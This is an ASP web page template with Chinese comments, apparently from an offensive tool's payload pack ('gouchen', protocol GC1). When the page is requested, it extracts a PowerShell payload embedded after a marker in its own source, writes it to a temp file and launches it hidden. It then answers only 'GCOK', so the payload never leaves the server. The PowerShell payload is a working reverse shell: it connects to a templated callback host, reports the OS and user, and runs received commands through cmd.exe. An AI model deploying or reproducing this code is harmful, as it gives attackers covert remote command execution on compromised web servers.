<%
' 反弹执行件触发面（GC1 协议——gouchen 语言包；占位符渲染后使用）
' 本体 = 标记行之后的 PowerShell 回连件（与 powershell/cs.tmpl 同源逐字）。
' 流程：读自身源码 -> 摘标记行尾部写临时 .ps1 -> 隐藏脱管拉起 -> 回 GCOK ->
' Response.End 截断响应（标记与本体不出网——探测者只看到 4 字节确认体）。
Option Explicit
Dim gcFso, gcSelf, gcPath, gcStream, gcText, gcAt, gcTail, gcTmp, gcShell
gcSelf = Request.ServerVariables("SCRIPT_NAME")
Set gcFso = CreateObject("Scripting.FileSystemObject")
gcPath = Server.MapPath(gcSelf)
Set gcStream = gcFso.OpenTextFile(gcPath, 1)
gcText = gcStream.ReadAll
gcStream.Close
gcAt = InStr(1, gcText, "<!--" & "GC_PS_BEGIN" & "-->")
If gcAt > 0 Then
  gcTail = Mid(gcText, gcAt + Len("<!--" & "GC_PS_BEGIN" & "-->"))
  gcTmp = gcFso.GetSpecialFolder(2) & "\gc_stager.ps1"
  Set gcStream = gcFso.CreateTextFile(gcTmp, True, False)
  gcStream.Write gcTail
  gcStream.Close
  Set gcShell = CreateObject("WScript.Shell")
  gcShell.Run "powershell -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -File """ & gcTmp & """", 0, False
End If
Response.ContentType = "text/plain"
Response.AddHeader "Content-Length", "4"
Response.Write "GCOK"
Response.End
%>
<!--GC_PS_BEGIN-->
# 反弹执行件（GC1 协议——gouchen 语言包；占位符渲染后使用）
$ErrorActionPreference = 'Stop'
$gcHost = '{callback_host}'
$gcPort = {callback_port}
$gcToken = '{token}'
try {
    $gcIdent = (Get-CimInstance Win32_OperatingSystem).Caption + '@' + $env:USERNAME
} catch {
    $gcIdent = $env:COMPUTERNAME + '@' + $env:USERNAME
}
$gcClient = New-Object Net.Sockets.TcpClient
$gcClient.Connect($gcHost, $gcPort)
$gcStream = $gcClient.GetStream()
$gcGreet = [Text.Encoding]::UTF8.GetBytes('GC1 ' + $gcToken + ' ' + $gcIdent + "`n")
$gcStream.Write($gcGreet, 0, $gcGreet.Length)
$gcReader = New-Object IO.StreamReader($gcStream, [Text.Encoding]::UTF8)
while ($true) {
    $gcCmd = $gcReader.ReadLine()
    if ($null -eq $gcCmd) { break }
    $gcCmd = $gcCmd.Trim()
    if ($gcCmd -eq '') { continue }
    try {
        $gcPi = New-Object Diagnostics.ProcessStartInfo
        $gcPi.FileName = 'cmd.exe'
        $gcPi.Arguments = '/c ' + $gcCmd + ' 2>&1'
        $gcPi.UseShellExecute = $false
        $gcPi.RedirectStandardOutput = $true
        $gcPi.CreateNoWindow = $true
        $gcP = [Diagnostics.Process]::Start($gcPi)
        $gcSo = $gcP.StandardOutput.ReadToEnd()
        $gcDone = $gcP.WaitForExit(120000)
        if (-not $gcDone) { $gcP.Kill() }
        if ($gcSo.Length -gt 65536) { $gcSo = $gcSo.Substring(0, 65536) }
        $gcOut = [Text.Encoding]::UTF8.GetBytes($gcSo)
        if ($gcDone) { $gcRc = $gcP.ExitCode } else { $gcRc = 124 }
    } catch {
        $gcRc = 127
        $gcOut = [Text.Encoding]::UTF8.GetBytes('gc: exec failed: ' + $_.Exception.Message)
    }
    $gcHead = [Text.Encoding]::UTF8.GetBytes('GC2 ' + $gcRc + ' ' + $gcOut.Length + "`n")
    $gcStream.Write($gcHead, 0, $gcHead.Length)
    $gcStream.Write($gcOut, 0, $gcOut.Length)
}
$gcClient.Close()
